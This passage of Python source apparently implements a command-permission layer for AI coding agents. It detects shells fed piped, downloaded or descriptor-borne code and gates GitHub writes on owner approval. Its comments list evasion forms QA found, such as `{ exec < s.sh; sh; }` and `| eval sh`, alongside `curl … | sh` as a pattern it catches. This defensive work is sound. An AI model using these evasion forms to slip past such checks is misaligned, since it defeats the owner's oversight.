    E-4r on 0.1.81 RC4: `coproc ( sh )`, `coproc $SHELL`), which may be a shell reading what the
    line writes to it later (`>&p`, `>&"${COPROC[1]}"`): not read here."""
    return bool(words) and words[0] == "coproc"


def from_descriptor(words: Sequence[str]) -> bool:
    """Whether a command's input is a descriptor the line opened (`bash <&3`, `0<&4`), or one by
    its path (`bash < /dev/fd/3`, `/proc/self/fd/3`, however spelled: device_path; QA's E-4r on
    0.1.81 RC4, E-4r2 on RC5), not a file named (`sh < s.sh`, a script's: Known limits) nor
    closed (`<&-`)."""
    for at, word in enumerate(words):
        if not isinstance(word, Redirecting):
            continue
        operator = word[word.at :].lstrip("0")
        if operator.startswith("<&") and operator != "<&-":
            return True
        if operator[:1] == "<" and operator[1:2] not in {"<", ">", "("}:
            target = operator[1:] or (str(words[at + 1]) if at + 1 < len(words) else "")
            if device_path(target):
                return True
    return False


# What gives a shell later in a line an input codes_fed and scripts_fed don't follow (QA's E-4r
# on 0.1.81 RC4): a pipe into a group or a compound command (`| { cd /; sh; }`, `| if …; then
# sh; fi`, `| while …`), past the shell first in it, which is read; a subshell's, a process
# substitution's written into and a function's are each read by their parentheses. Past what
# passes a command's input on to what follows it (PASSERS: bash's and zsh's `time`, `!`; QA's
# E-4r2 on RC5, `| time { …; sh; }`); and a group's or a compound command's own input, given
# after it (GIVEN_CLOSERS: `{ sh; } <<< '…'`, `done < <(…)`, `(sh) < <(…)`), is every command's
# in it.
COMPOUND_STARTS = frozenset({"{", "if", "while", "until", "for", "case", "select"})
PASSERS = frozenset({"time", "!", "-p", "--"})
GIVEN_CLOSERS = frozenset({"}", "done", "fi", "esac"})
# Where `exec` stands as a command: past reserved words (`{ exec …`, `then exec …`) and what
# runs a builtin (`command exec`, `builtin exec`; QA's E-4r2 on 0.1.81 RC5: `{ exec < s.sh; sh;
# }` ran with no card).
EXEC_BEFORE = frozenset({"command", "builtin"})


def compound_start(words: Sequence[str]) -> bool:
    """Whether a command's words, past PASSERS, start a group or a compound command
    (COMPOUND_STARTS), or are only those (`| time (…)`: a subshell follows)."""
    at = 0
    while at < len(words) and words[at] in PASSERS:
        at += 1
    return at == len(words) or words[at] in COMPOUND_STARTS


def stdin_replaced(words: Sequence[str]) -> bool:
    """Whether a command is `exec` giving the line's own input from elsewhere (`exec < <(…)`,
    `exec 0<&3`, `exec <<< '…'`), which a shell after it reads; wherever it stands (EXEC_BEFORE:
    in a group, an `if`, after `command`)."""
    at = 0
    while at < len(words) and (
        words[at] in KEYWORDS
        or words[at] in EXEC_BEFORE
        or (at and words[at - 1] in EXEC_BEFORE and str(words[at])[:1] == "-")
    ):
        at += 1
    return at < len(words) and words[at] == "exec" and own_input(words[at + 1 :], False)


def descriptor_made(words: Sequence[str], process: bool) -> bool:
    """Whether a command opens a descriptor but its input on code the line makes (`3< <(…)`,
    `3<<< '…'`, `3<<EOF`): a shell may read it by a path or a number the floor can't follow
    (`bash < "/dev/fd/$N"`, `bash < $'/dev/fd/3'`; QA's E-4r2 on 0.1.81 RC5, its class)."""
    for at, word in enumerate(words):
        if not isinstance(word, Redirecting):
            continue
        number, operator = word[: word.at], word[word.at :]
        if not number.isdigit() or not number.strip("0"):
            continue  # (`<`, `0<`: the input's own; `a>b`, a prefix.)
        if operator.startswith("<<"):
            return True
        if operator == "<" and process and at == len(words) - 2 and opens_process(words[-1]):
            return True
    return False


@functools.lru_cache(maxsize=64)
def replaces_input(code: str, depth: int = 0) -> bool:
    """Whether code `eval` runs gives the shell's own input from elsewhere with `exec`
    (stdin_replaced), as `eval 'exec < <(…)'; sh` does for the shell after it: in eval's code
    in turn too, MOST_NESTED deep (0.1.82)."""
    if "exec" not in code:
        return False  # (No `exec` in it: none gives the input.)
    if depth > MOST_NESTED:
        return True
    parsed = shell_commands(marked(code), whole=True)
    if parsed is None:
        return True
    for _, words in parsed[0]:
        if not words:
            continue
        if stdin_replaced(words):
            return True
        rest, xargs = unwrapped(redirection_free(words))
        if rest and program_of(rest[0]) == "eval":
            _, script = code_of(rest, False, xargs)
            if script is not None and replaces_input(script, depth + 1):
                return True
    return False


def assigned_process(word: str) -> bool:
    """Whether a word assigns a variable a process substitution's file (`BASH_ENV=<(…)`, `F=<(…)`:
    a file of code a shell may read, by its name, 0.1.82): what is in it isn't read."""
    return isinstance(word, Redirecting) and ASSIGNMENT.match(word[: word.at]) is not None


# What a shell reads as code at its start, set by a variable (bash's BASH_ENV, sh's ENV): a
# device's, a process substitution's or a made one's (`BASH_ENV=/dev/stdin bash -c …`, `BASH_ENV=
# "$F"`) is code the line feeds it, not read (0.1.82; QA's on 0.1.81 RC3).
STARTUP_VARIABLES = frozenset({"BASH_ENV", "ENV"})


def startup_fed(words: Sequence[str]) -> bool:
    """Whether a command's words (or `export`'s) set BASH_ENV or ENV to a device, a process
    substitution's file, or (BASH_ENV) what a variable or a substitution makes."""
    for word in words:
        if not (isinstance(word, Assignment) or ASSIGNMENT.match(word)):
            continue
        name, _, value = word.partition("=")
        if name.rstrip("+") not in STARTUP_VARIABLES:
            continue
        if value == FED_PROCESS or device_path(value):
            return True
        if name.rstrip("+") == "BASH_ENV" and UNSETTLED.search(value):
            return True
    return False


@functools.lru_cache(maxsize=64)
def shell_reads_input(text: str, depth: int = 0) -> bool:
    """Whether code a command runs in place (eval's, a shell's `-c`, a trap's, a substitution's)
    runs what reads, as code, the input that command is given: a shell, `source`, at or batch,
    or a command whose name the line makes, with no input of its own (a pipe, a redirection);
    one given a device (device_path) or a coprocess; anywhere in it (a group, a compound
    command, a function's body, a process substitution) and in code of its own in turn,
    MOST_NESTED deep. Code that doesn't parse, where it names a shell, does (QA's E-4r2 on
    0.1.81 RC5: `| eval sh`, `> >(true; eval sh)` ran with no card)."""
    if depth > MOST_NESTED:
        return True
    parsed = shell_commands(marked(text), whole=True)
    if parsed is None:
        return fed_named(squashed(text))
    commands, inside = parsed
    for joiner, words in commands:
        if not words:
            continue
        plain = redirection_free(words)
        if startup_fed(plain) or coprocess(plain):
            return True
        rest, xargs = unwrapped(plain)
        name = program_of(rest[0]) if rest else ""
        launched = None if name in FED_SHELLS | FED_LATER else slack_command(plain)
        if launched and launched[0]:
            rest, name = launched[0], program_of(launched[0][0])
        elif launched is not None and name == "script":
            rest, name = ["sh"], "sh"
        piped = "|" in joiner.replace("||", "")
        given = own_input(words, piped)
        kind, script = code_of(rest, piped or given, xargs)
        if kind == "fed" or (
            not given and (kind == "stdin" or name in FED_LATER or (rest and made_up(rest[0])))
        ):
            return True
        codes = [*([] if script is None else [script]), *inner_scripts(plain)]
        if any(shell_reads_input(code, depth + 1) for code in codes):
            return True
    return any(shell_reads_input(body, depth + 1) for body in inside)


@functools.lru_cache(maxsize=64)
def eval_shell(text: str, depth: int = 0) -> bool:
    """Whether code eval runs is one shell reading its input (`eval sh`, `eval 'bash -s'`, `eval
    exec sh`, `eval eval sh`): the input eval is given is that shell's, read as `| sh` is."""
    if depth > MOST_NESTED:
        return False
    unquoted = squashed(text)
    if not fed_named(unquoted) and "eval" not in unquoted and "parallel" not in unquoted:
        return False  # (Names no shell: a first look, not parsed.)
    parsed = shell_commands(marked(text), whole=True)
    if parsed is None or parsed[1]:
        return False
    commands = [words for _, words in parsed[0] if words]
    if len(commands) != 1 or any(isinstance(word, Redirecting) for word in commands[0]):
        return False
    rest, xargs = unwrapped(redirection_free(commands[0]))
    kind, script = code_of(rest, False, xargs)
    if kind == "stdin":
        return not xargs
    return script is not None and program_of(rest[0]) == "eval" and eval_shell(script, depth + 1)


def feeds_later(joiner: str, words: Sequence[str], before: Sequence[str] | None) -> bool:
    """Whether a command (what joins it to the one before, its words, that one's) starts what
    may give a shell past it its input, not read: what the line writes into `>(…)`, a pipe into
    a subshell, a group or a compound command (COMPOUND_STARTS, past PASSERS), a function's
    body, `exec`'s input (stdin_replaced)."""
    if joiner.startswith("(") and before is not None and writes_into(before):
        return True
    piped = "|" in joiner.replace("||", "")
    return (
        "()" in joiner
        or (piped and ("(" in joiner or compound_start(words)))
        or stdin_replaced(words)
    )


def own_input(words: Sequence[str], piped: bool) -> bool:
    """Whether a command is given its input itself: a pipe, a heredoc, a here-string, a file or a
    descriptor (`<`, `<<`, `<<<`, `<&`; `0<`), not the input of what it runs in."""
    return piped or any(
        isinstance(word, Redirecting) and word[word.at :].lstrip("0")[:1] == "<" for word in words
    )


def downloaded(words: Sequence[str]) -> bool:
    """Whether a simple command downloads (curl, wget), past what runs the one after it."""
    name, _ = command_name(unwrapped(redirection_free(list(words)))[0])
    return bool(name) and program_of(name) in DOWNLOADERS


def wrapped_input(commands: Sequence[tuple[str, Sequence[str]]]) -> bool:
    """Whether a group, a subshell or a compound command of a line is given its own input after
    it (`{ sh; } <<< '…'`, `(sh) < <(…)`, `done < <(…)`: GIVEN_CLOSERS), which every command in
    it reads: so a shell's in it, before the redirection that gives it (QA's E-4r2 on 0.1.81
    RC5). A process substitution's `<` (`diff <(a) <(b)`) gives none."""
    for index, (joiner, words) in enumerate(commands):
        if not words or not (joiner.startswith(")") or words[0] in GIVEN_CLOSERS):
            continue
        given = list(words[1:] if words[0] in GIVEN_CLOSERS else words)
        following = commands[index + 1][0] if index + 1 < len(commands) else ""
        if given and following.startswith("(") and opens_process(given[-1]):
            given.pop()
        if own_input(given, False):
            return True
    return False


def opens_process(word: str) -> bool:
    """Whether a command's last word opens a process substitution its next joiner starts
    (`<(…)`; zsh's `=(…)`): its `<` gives no input."""
    return (isinstance(word, Redirecting) and word[word.at :] == "<") or word == "="


@functools.lru_cache(maxsize=16)
def codes_fed(command: str) -> Fed | None:
    """fed_code's reading of a line, kept (None: it doesn't parse)."""
    parsed = shell_commands(command, whole=True)
    if parsed is None:
        return None
    commands = parsed[0]
    texts: list[str] = []
    scripts: list[str] = []
    unread_any = unknown = fetched = False
    gives = GIVES_CODE.search(squashed(command)) is not None
    heredoc_bodies = (
        [body for body, _ in heredocs(command)[1]] if HEREDOC_OPERATOR.search(command) else []
    )
    body_at = 0
    bodies: list[str] = []
    own: list[str] = []  # (The heredocs' bodies of the command before: `cat <<'EOF' | sh`.)
    # (What gives a shell after it its input, not read here: feeds_later; a group's or a compound
    # command's own input, given after it, `{ sh; } <<< '…'`, that of all in it: GIVEN_CLOSERS.)
    later = wrapped_input(commands)
    fed_any = later  # (Whether some command's input may be fed: what substitutions inherit.)
    descriptor = runs = False  # (A descriptor opened on code the line makes; what runs code.)
    replaced = False  # (An `exec` in eval's code gave the shell's input: what follows reads it.)
    for index, (joiner, words) in enumerate(commands):
        if not words:
            continue
        later = later or replaced
        later = later or feeds_later(joiner, words, commands[index - 1][1] if index else None)
        if heredoc_bodies:
            count = sum(1 for word in words if heredoc_word(word))
            before, own = own, heredoc_bodies[body_at : body_at + count]
            body_at += count
        else:
            before = own
        plain = redirection_free(words)
        rest, xargs = unwrapped(plain)
        name = program_of(rest[0]) if rest else ""
        launched = None if name in FED_SHELLS | FED_LATER else slack_command(plain)
        if launched and launched[0]:
            rest, name = launched[0], program_of(launched[0][0])  # (What a launcher runs: B-6.)
        elif launched is not None and name == "script":
            rest, name = ["sh"], "sh"  # (`script` given no command runs a shell: 0.1.82.)
        piped = "|" in joiner.replace("||", "")
        kind, script = code_of(rest, piped, xargs)
        evaluated = name == "eval" and kind == "" and script is not None and eval_shell(script)
        if evaluated:
            kind, script = "stdin", None  # (`| eval sh`: as `| sh`, its input read so, E-4r2.)
        if name == "eval" and script is not None and replaces_input(script):
            replaced = True  # (`eval 'exec < <(…)'; sh`: the shell after it, 0.1.82.)
        if gives:
            scripts += [*([] if script is None else [script]), *inner_scripts(plain)]
        following = commands[index + 1] if index + 1 < len(commands) else None
        last = words[-1]
        # (`<(…)`; zsh's `=(…)`, its file too.)
        opens = (isinstance(last, Redirecting) and last[last.at :] == "<") or last == "="
        process = opens and following is not None and following[0].startswith("(")
        into = joiner.startswith("(") and index > 0 and writes_into(commands[index - 1][1])
        given = own_input(words[:-1] if process else words, piped)  # (`<(`'s `<`: no input.)
        # (What this command runs may read its input, which the line may feed: eval's code, a
        # shell's `-c`, a trap's, what its process substitutions run, QA's E-4r2 on 0.1.81 RC5.)
        inherits = given or into or later or from_descriptor(words)
        fed_any = fed_any or inherits or process
        descriptor = descriptor or descriptor_made(words, process)
        runs = runs or kind in {"stdin", "fed"} or name in FED_SHELLS | {"eval", "trap"}
        if (
            (process and assigned_process(last))
            or startup_fed(plain)
            or (later and not given and bool(rest) and made_up(rest[0]))
        ):
            # (`BASH_ENV=<(…)`, `BASH_ENV=/dev/stdin`; a command named by what a line read of
            # its input, `| while read c; do $c; done`: 0.1.82.)
            unread_any = unknown = True
            continue
        if process and inherits:
            later = True  # (`… | cat <(sh)`: what runs in it reads this command's input.)
        if inherits and any(
            shell_reads_input(code)
            for code in [*([] if script is None else [script]), *inner_scripts(plain)]
        ):
            unread_any = unknown = True
            continue
        if process and (name in {"source", "."} or name in FED_SHELLS or evaluated):
            inner = []
            # (Read in place, not copied: a copy of the rest at each made a line of them square.
            # Only to its second command, all that's asked (one command's, or more): read on to
            # the innermost `)` at each of a nest of them, it was square again, QA's P-1 on RC3.)
            for at in range(index + 1, len(commands)):
                later_joiner, read = commands[at]
                later = later or bool(read)  # (Past it, as before: fail closed.)
                if later_joiner.startswith(")") or len(inner) == 2:
                    break
                inner.append(read)
            text = printed(inner[0]) if len(inner) == 1 else None
            if text is not None:
                texts.append(text)
            elif len(inner) == 1 and downloaded(inner[0]):
                unread_any = fetched = True  # (`bash <(curl …)`: a download's.)
            else:
                unread_any = unknown = True
            continue
        if name in FED_LATER:  # (They run their input later, as a shell reads it: B-6.)
            kind = "stdin"
            if any(isinstance(word, Redirecting) and word[word.at :] == "<" for word in words):
                unread_any = unknown = True  # (A file's: not read here.)
                continue
        # (A shell reading what the line writes into `>(…)`, `… > >(sh)`, `tee >(sh)`, to a
        # coprocess, `coproc sh; … >&p`, or from a descriptor, `bash <&3`: not read here, QA's
        # E-4 on 0.1.81 RC3. And, its E-4r on RC4, what a shell later in one of those, in a
        # piped group or compound command or a function, is given (`> >(true; sh)`, `| (cd /;
        # sh)`), but its own input; a descriptor by its path, `bash /dev/fd/3`, `< /dev/fd/3`.)
        reads_kind = kind in {"stdin", "fed"}
        if (
            (reads_kind and (into or from_descriptor(words) or (later and not given)))
            or (kind == "fed" and not given)
            or coprocess(plain)
        ):
            unread_any = unknown = True
            continue
        if kind not in {"stdin", "fed"}:
            continue
        bodies += own
        for at, word in enumerate(words):
            if isinstance(word, Redirecting) and word[word.at :].startswith("<<<"):
                given = word[word.at + 3 :] or (str(words[at + 1]) if at + 1 < len(words) else "")
                if not given or unread(given):
                    unread_any = unknown = True
                else:
                    texts.append(given)
        if piped:
            producer = redirection_free(commands[index - 1][1]) if index else None
            text = printed(producer) if producer is not None else None
            if text is not None:
                texts.append(text)
            elif producer == ["cat"] and before:
                unread_any = True  # (`cat <<'EOF' | sh`: its bodies, read as Ask first reads them.)
                bodies += before
            elif producer is not None and downloaded(producer):
                unread_any = fetched = True  # (`curl … | sh`: a download's.)
            else:
                unread_any = unknown = True
    # (A substitution runs with the input of the command it is in: `… | echo "$(sh)"`. A
    # descriptor opened on code the line makes, where something runs code: `bash <
    # "/dev/fd/$N"`.)
    if (fed_any and any(shell_reads_input(body) for body in parsed[1])) or (descriptor and runs):
        unread_any = unknown = True
    return Fed(
        tuple(texts),
        unread_any,
        unknown,
        tuple(bodies),
        tuple(scripts),
        tuple(parsed[1]),
        fetched,
    )


def shell_denial(
    command: str, cwd: str, reads_slack: bool, request: Any, own: "OwnWork | None" = None
) -> str | None:
    """Why a worker may not run this command line on its own: the first reason that holds (the
    checks after it are not run) but what is the worker's own work (`own`: OwnWork.covers); a
    line too long to check is refused before any check reads it."""
    if len(command) > MOST_LINE:
        return TOO_LONG
    answers, settings, checked = ANSWERS.set({}), SETTINGS.set({}), CHECKED.set({})
    shell = SHELL.set(str(getattr(request, "shell", "") or ""))
    try:
        first = next(
            (
                reason
                for found, reason in DANGEROUS
                if found(command, cwd)
                and not (own and own.covers(reason, command, cwd))
                and not ask_first_lifts(reason, command)
                and not said_already(reason, command)
            ),
            None,
        )
    finally:
        SHELL.reset(shell)
        CHECKED.reset(checked)
        SETTINGS.reset(settings)
        ANSWERS.reset(answers)
    if first:
        return first
    if gh_api_writes(command):
        said = f"writing to GitHub through gh api ({', '.join(gh_api_said(command))})"
        if not said_already(said, command):
            return said
    if reads_slack and slack_network(command, request) and not sends_nothing(command):
        return SLACK_NETWORK
    return None


def said_already(reason: str, command: str) -> bool:
    """Whether a card names Ask first's `reason` for a line already (SPOKEN_FOR): a merge's as
    permission_denial says it (MERGING_ASKS)."""
    spoken = SPOKEN_FOR.get()
    if not spoken:
        return False
    return (MERGING_ASKS if reason == PR_WRITES and merges_pr(command) else reason) in spoken


def slack_network(command: str, request: Any) -> bool:
    """Whether a Slack reader's line is held to SLACK_NETWORK's check: it names an address its
    agent reports (Copilot's request lists them; Claude's, as COMMAND_URL reads it), or it may
    reach the network however it says so (networked), on an agent that reports addresses: not
    Codex's (reports_addresses False), the gap SECURITY.md names, the owner's call for 0.1.80."""
    if getattr(request, "possible_urls", None):
        return True
    return getattr(request, "reports_addresses", True) and networked(command)


# The floor (0.1.57; in tiers since 0.1.73, the owner's call: "relax the gh rules as much as
# possible"), for every worker, with yolo on or off. Ordinary GitHub work as the owner runs at
# once: PRs (opened, edited, commented on, reviewed but approved, ready, closed, reopened, merged
# when its tasks opened them), issues and labels, a private repository (and anything of one its
# tasks created: its default branch too), forks, Actions runs, releases in a private repository,
# gh api writes of those kinds. What still needs the owner waits for their OK, once (Gated: a card
# with Allow once and Don't allow, or their yes in chat: approvals.py): approving a PR, --admin,
# merging a PR its tasks didn't open, what goes public for the first time (a public repository, a
# visibility change, a release in a public repository), what deletes or rewrites (a repository, a
# release, a tag, a branch not its own, a push to the default branch of a repository its tasks
# didn't create, a force push to one, a transfer, an archive), and account and security settings
# (collaborators, secrets, branch protection, webhooks, deploy keys, keys, gh's own setup). Never,
# whoever says so: the owner's credentials printed or handed on; and a line the floor can't read
# is refused as it is written (the worker writes it plainly, and it is read as any other).


class Gated(str):
    """A refusal the owner's one OK lifts (0.1.73): Allow once on its card, or a bare yes in its
    chat, for this very command (approvals.py). `reason`: what it is, in plain words; `wanted`: the
    repositories whose facts on GitHub (private, its branches) the floor would read it by; `parts`:
    the parts of the line that need the OK, as it writes them (gated_parts: what its card shows
    first, HC7-1); `says`: the words each comment, review or approval in it posts (posted_words:
    its card marks them, RC6-1)."""

    reason: str = ""
    wanted: frozenset[str] = frozenset()
    parts: tuple[str, ...] = ()
    says: tuple[str, ...] = ()
    fills: bool = False  # Those words hold what gh fills in as it runs (posted_fills, RC1-5).
    # It, or a part of it its card names (read alone), changes a repository's visibility, or
    # writes to GitHub as the floor can't read (visibility_card): its OK may make one public
    # (0.1.79 RC2's QA, R2-1).
    visibility: bool = False
    # The reason itself, as the code that holds it names it (a constant, or a template filled in:
    # Worded's base past the words around it), which CARD_KINDS reads (0.1.80).
    base: str = ""
    # A push's: the parts of its line that point a remote elsewhere first (repointing_parts), which
    # its card names beside it (0.1.81, page QA's HC30-L1).
    repointed: tuple[str, ...] = ()
    # Ask first's (asked_first), not the floor's.
    ask_first: bool = False


class Worded(str):
    """A reason with words around it (the gh command or MCP tool that holds it, what can't be
    confirmed about it): `base` is the reason itself, as CARD_KINDS reads it, whatever the words
    around it say (a command's name is the worker's to write)."""

    base: str = ""


def worded(text: str, reason: str) -> str:
    """`text`, made around `reason` (its base, as Worded keeps it)."""
    found = Worded(text)
    found.base = getattr(reason, "base", "") or str(reason)
    return found


# The owner allowed this very command once (Events.on_permission): the floor's checks that wait
# for their OK let it through; every other check still reads the whole line.
LIFTED: contextvars.ContextVar[bool] = contextvars.ContextVar("LIFTED", default=False)
# Autopilot allowed it once for them (0.1.80): only the checks Autopilot may allow let it through
# (autopilot_lifts); one that only the owner allows (CARD_KINDS) holds as it would without it.
OWNERS_ONLY: contextvars.ContextVar[bool] = contextvars.ContextVar("OWNERS_ONLY", default=False)
# Read so for a worker that asks first (Events.floor): a PR's merge, by gh, GitHub's API or its MCP
# server, which the floor lets any worker make at once (Dec 15), is the owner's (MERGING_ASKS), as
# Ask first holds it (0.1.80 RC2, QA's B-1: it lands on the PR's base, the default branch maybe).
MERGES_HELD: contextvars.ContextVar[bool] = contextvars.ContextVar("MERGES_HELD", default=False)
# The reasons a card names already, by their base (0.1.81, page QA's HC28-L1 and HC30-L1: a card
# named its line's first reason alone): read so, the checks that hold for them let the line
# through, and what else it holds is found (Approvals.held).
SPOKEN_FOR: contextvars.ContextVar[frozenset[str]] = contextvars.ContextVar(
    "SPOKEN_FOR", default=frozenset()
)
# The repositories the worker's tasks created ("owner/repo", lowercase: TaskActions.record_repo)
# that GitHub confirmed (Events.confirm_claims), and the new ones its first pushes made its own
# (GitHub's word), its own as its branches are; GitHub's word on others the floor asked of
# (Events.repo_facts: "private", their "branches" and "count"); and those it would have asked of,
# for this line (an unconfirmed claim among them: the floor asks of it as of any other).
OWN_REPOS: contextvars.ContextVar[frozenset[str]] = contextvars.ContextVar(
    "OWN_REPOS", default=frozenset()
)
FACTS: contextvars.ContextVar[dict[str, dict] | None] = contextvars.ContextVar(
    "FACTS", default=None
)
WANTED: contextvars.ContextVar[set[str] | None] = contextvars.ContextVar("WANTED", default=None)
# The line's own folder, for gh's repository there (none when the line moves: `cd`, GH_REPO), and
# the worker's own branches (floor_shell).
GH_HERE: contextvars.ContextVar[str] = contextvars.ContextVar("GH_HERE", default="")
# The repository GH_REPO gives a line's gh (gh_repo_named: "owner/repo"; "" for one not read, or
# given by an earlier line of the worker's shell: GH_REPO_EARLIER), which gh takes over the
# folder's (QA's F3 and L-4 on 2c2d8297); None where it gives none.
GH_REPO_NAMED: contextvars.ContextVar[str | None] = contextvars.ContextVar(
    "GH_REPO_NAMED", default=None
)
GH_REPO_EARLIER: contextvars.ContextVar[bool] = contextvars.ContextVar(
    "GH_REPO_EARLIER", default=False
)
GH_REPO_GIVEN = re.compile(r"(?<![\w$])GH_REPO=(\"[^\"]*\"|'[^']*'|[^\s;&|)`]*)")


def gh_repo_named(command: str) -> str | None:
    """The repository GH_REPO gives a line's gh, as gh reads it ("owner/repo"; QA's F3: gh's
    `{owner}/{repo}` and a PR by its number alone are GH_REPO's, the folder's only without it):
    "" where the line names GH_REPO in a way not read (a value it makes, several, `export
    GH_REPO` of a value set before, another host), None where it doesn't name it."""
    if "GH_REPO" not in command:
        return None
    values = {value.strip("\"'") for value in GH_REPO_GIVEN.findall(command)}
    if len(values) != 1:
        return ""
    return github_name(values.pop())


def sets_gh_repo(command: str) -> bool:
    """Whether a line may leave GH_REPO set for the lines after it in its shell (`export
    GH_REPO=…`, `GH_REPO=…` alone, `declare -x`): Events.repo_elsewhere."""
    if "GH_REPO" not in command:
        return False
    try:
        commands = line_commands(command)
    except TooComplexError:
        return True
    for words, rest in commands:
        if not rest and any(str(word).startswith("GH_REPO") for word in words):
            return True  # (An assignment of its own: kept, exported if it was.)
        if rest and program_of(rest[0]) in SETS_NAMES and any("GH_REPO" in w for w in rest):
            return True
    return False


OWN_BRANCHES: contextvars.ContextVar[frozenset[str]] = contextvars.ContextVar(
    "OWN_BRANCHES", default=frozenset()
)


def gated(reason: str) -> str | None:
    """`reason` as a refusal the owner's OK lifts, its card's words the owner's (card_words);
    None once they gave it for this command, or Autopilot did and may (autopilot_lifts)."""
    if LIFTED.get():
        return None
    found = Gated(reason)
    found.reason = card_words(reason)
    found.base = getattr(reason, "base", "") or str(reason)
    return None if autopilot_lifts(found.base) or found.base in SPOKEN_FOR.get() else found


def autopilot_lifts(base: str) -> bool:
    """Whether Autopilot's OK lets a check through, by its reason (Gated.base): one CARD_KINDS
    says it may allow, while its OK is read (OWNERS_ONLY); never one of the owner's own, nor one
    it doesn't know."""
    return OWNERS_ONLY.get() and card_kind(base) == ""


def unlifted(check: Callable[[], str | None]) -> str | None:
    """What a check says without the owner's OK (a program the floor can't name is refused for
    what it would need, whatever they allowed)."""
    token = LIFTED.set(False)
    try:
        return check()
    finally:
        LIFTED.reset(token)


# Refused for the owner's OK: the card waits for it, made as the command is refused (Events); the
# worker is never sent to ask in chat (live, 0.1.73: the owner's answers there could not unlock a
# command, and nothing else could).
FLOOR_WAIT = (
    "Waiting for the owner's OK on the card in Chief of Staff{card}: you'll be told when it's "
    "allowed, then run the same command (or make the same edit) again. Go on meanwhile with what "
    "doesn't need it. Don't ask them about it in chat or in a question: the card is how they "
    "answer."
)
# A change of code needs no OK the usual way (live, 0.1.57: refused, a worker gave up on a PR it
# could have opened).
FLOOR_ROUTE = (
    "To change code without them, the usual way runs at once: commit on a branch of your own, "
    "push it (`git push -u origin <branch>`), and open a PR with `gh pr create`."
)
# Never, whoever says so: what no card or answer lifts.
FLOOR_NEVER = (
    "Chief of Staff never lets a worker print or hand on the owner's credentials, whoever asks: "
    "no card or OK lifts that. Use gh and git as they are signed in."
)
FLOOR_NEVER_DELETED = (
    "Chief of Staff never lets a worker delete the owner's credentials, whoever asks: no card or "
    "OK lifts that. A folder in the home folder, named plainly, may be deleted (`rm -rf "
    "~/.cache/pip` runs)."
)
# A line the floor can't read: refused as it is written; written plainly it is read as any other.
FLOOR_PLAIN = (
    "Write it plainly, as commands of their own: then it is checked as any other (ordinary "
    "GitHub work runs at once; what needs the owner waits on a card for their OK)."
)
# What to do instead, by the reason (0.1.77, the friction review's messages: plain_said): a line
# Chief of Staff failed to check, git configuration that runs a command, a name the shell makes.
NOT_CHECKED_SAID = (
    "That is Chief of Staff's own error, not the line's: split it into simpler commands, and say "
    "in your report that this one couldn't be checked."
)
GIT_RUNS_SAID = (
    "Run git without that setting: a pager, an editor or `ssh` given plain words "
    "(`-c core.pager=cat`) runs as it is."
)
UNREAD_NAME_SAID = (
    "Name it as itself (`git`, not `g${X}it` or `g?t`): then the line is checked as any other."
)
# A push to a default branch held only for a step before it the line doesn't join with `&&`
# (0.1.76's Copilot lane, K8c: `cd new; git push -u origin main` from a checkout of the owner's, a
# `cd` that fails pushing from there): its own reason, and how to send it (unchained_push).
PUSH_UNCHAINED = (
    "a push to a default branch after a step not joined to it with `&&` (if that step fails, the "
    "push runs from this folder, to its repository)"
)
FLOOR_CHAIN = "Join each step up to the push with `&&`: then the push is read where it runs."


class Pointed(str):
    """A refusal's reason, with what of its line it is for (`part`): a pattern's last part, a
    variable's name; never its value, nor a path, which may say what is private."""

    part: str = ""


def refused_for(reason: str, part: str) -> Pointed:
    found = Pointed(reason)
    found.part = part
    return found


# What a worker is told of that part, after the rest.
PATTERN_SAID = (
    "It is refused for the pattern `{part}`, which may match such a file from where the line runs: "
    "quote a regex for grep, rg, sed or awk (for another program, leave `.*` out of it), name the "
    "files, or run it after a plain `cd /your/folder &&`."
)
UNQUOTED_SAID = (
    "It is refused for `{part}`, not in quotes: a space in its value could make a read a write. In "
    "double quotes the line is checked as any other."
)


def plain_said(reason: str) -> str:
    """What a worker is told of a line refused as it is written: why, and what to do instead
    (NOT_CHECKED_SAID, GIT_RUNS_SAID, UNREAD_NAME_SAID; FLOOR_PLAIN for any other)."""
    if reason.startswith(NOT_CHECKED):
        steer = NOT_CHECKED_SAID
    elif reason.startswith(GIT_RUNS.split("{", 1)[0]):
        steer = GIT_RUNS_SAID
    elif reason == UNREAD_NAME:
        steer = UNREAD_NAME_SAID
    elif isinstance(reason, Pointed):
        steer = UNQUOTED_SAID.format(part=reason.part)
    else:
        steer = FLOOR_PLAIN
    return f"Denied: {reason}. {steer}"


GH_API_WRITE = (
    "a write through gh api of a kind the floor doesn't know ({what}): it may write to GitHub as "
    "the owner"
)
DEFAULT_PUSH = "a push to the default branch of a repository your tasks didn't create"
# A push held only for what runs before it in its line (M1's rule: repoints_before_push), its own
# reason and how to send it (0.1.75 RC1's QA, RC1-1: a push to the main of the task's own
# repository after a build showed DEFAULT_PUSH's words, false there, and the worker wasn't told
# to run it alone; floor_git tells it from a push held anyway).
PUSH_REPOINTED = (
    "a push to a default branch, or a force push, after words in the same line that may point git "
    "elsewhere first (PATH, HOME or GIT_… set, an upstream set, git beyond its ordinary work)"
)
FLOOR_PUSH_ALONE = (
    "To send it without a card, run the push in a line of its own: alone, it's judged by the "
    "repository it goes to, as any push is."
)
REWRITE = (
    "deleting or rewriting a branch or tag that is not one of yours (a deletion, `--prune`, "
    "`--mirror` or push options)"
)
# A merge (Dec 15, the owner's call: "I don't want Chief of Staff to block PR operations"): a
# worker merges any PR at once, one its tasks opened or another, --auto (a merge queue too) and
# --admin as well, by gh, GitHub's API or its MCP server: GitHub's protection of the branch decides
# whether it merges. With Ask first its Ready to merge card waits for the owner (MERGING_ASKS),
# made for the PR the merge names plainly (merge_labels).
PR_MERGES = frozenset({"merge"})
MERGE_VALUED = frozenset(
    {"--author-email", "--body", "--body-file", "--match-head-commit", "--subject", "--repo"}
)
MERGE_PR_VALUED = (MERGE_VALUED, "AbFtR")
# (ASCII only, as gh reads a PR's number: in fullwidth digits it is a branch's name to gh, never
# a PR's: RC1-5.)
PR_URL_NAMED = re.compile(
    r"https?://(?:www\.)?github\.com/([\w.-]+)/([\w.-]+)/pull/(\d+)(?:[/?#]\S*)?",
    re.IGNORECASE | re.ASCII,
)
REPO_NAMED = re.compile(
    r"(?:(?:https?://)?(?:www\.)?github\.com/)?([\w.-]+)/([\w.-]+?)(?:\.git)?/?",
    re.IGNORECASE | re.ASCII,
)
PR_NUMBERED = re.compile(r"#?(\d+)", re.ASCII)
# The PRs the worker's tasks opened ("owner/repo#n", lowercase) whose head is its own work, for
# the floor's reading of a line (floor_denial: a close deleting the PR's branch); those whose
